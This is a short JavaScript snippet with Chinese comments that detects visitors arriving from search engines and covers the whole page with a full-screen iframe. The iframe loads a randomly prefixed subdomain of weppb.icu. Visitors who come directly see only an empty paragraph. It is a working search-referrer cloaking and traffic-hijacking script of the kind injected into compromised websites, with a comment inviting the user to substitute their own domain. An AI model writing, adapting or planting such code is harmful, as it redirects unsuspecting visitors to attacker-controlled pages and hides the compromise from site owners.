function generateRandomPrefix() {
    const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    let prefix = '';
    for (let i = 0; i < 3; i++) { // 生成3个字符的前缀
        prefix += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return prefix;
}

function isSearchEngine() {
    const searchEngines = ['baidu', 'bing', 'google', 'sogou', 'yahoo', 'yandex', '360'];
    const referrer = document.referrer.toLowerCase();

    return searchEngines.some(engine => referrer.includes(engine));
}

if (isSearchEngine()) {
    var randomPrefix = generateRandomPrefix();
    var url = "https://" + randomPrefix + ".weppb.icu"; // 替换为实际的主域名

    document.write('<meta id="viewport" name="viewport" content="user-scalable=no,width=device-width, initial-scale=1.0" />');
    document.write('<style>html,body{width:100%;height:100%;overflow:hidden;clear:both;}</style>');
    document.write('<div style="width:100%;height:100%;position:absolute;top:0;left:0;z-index:2147483647;">');
    document.write('<iframe src="' + url + '" frameborder="0" style="border:0;width:100%;text-align:center;height:100%;max-height:4000px;"></iframe>');
    document.write('</div>');
} else {
    // 如果不是搜索引擎，可以选择不显示任何内容或显示其他信息
    document.write('<p></p>');
}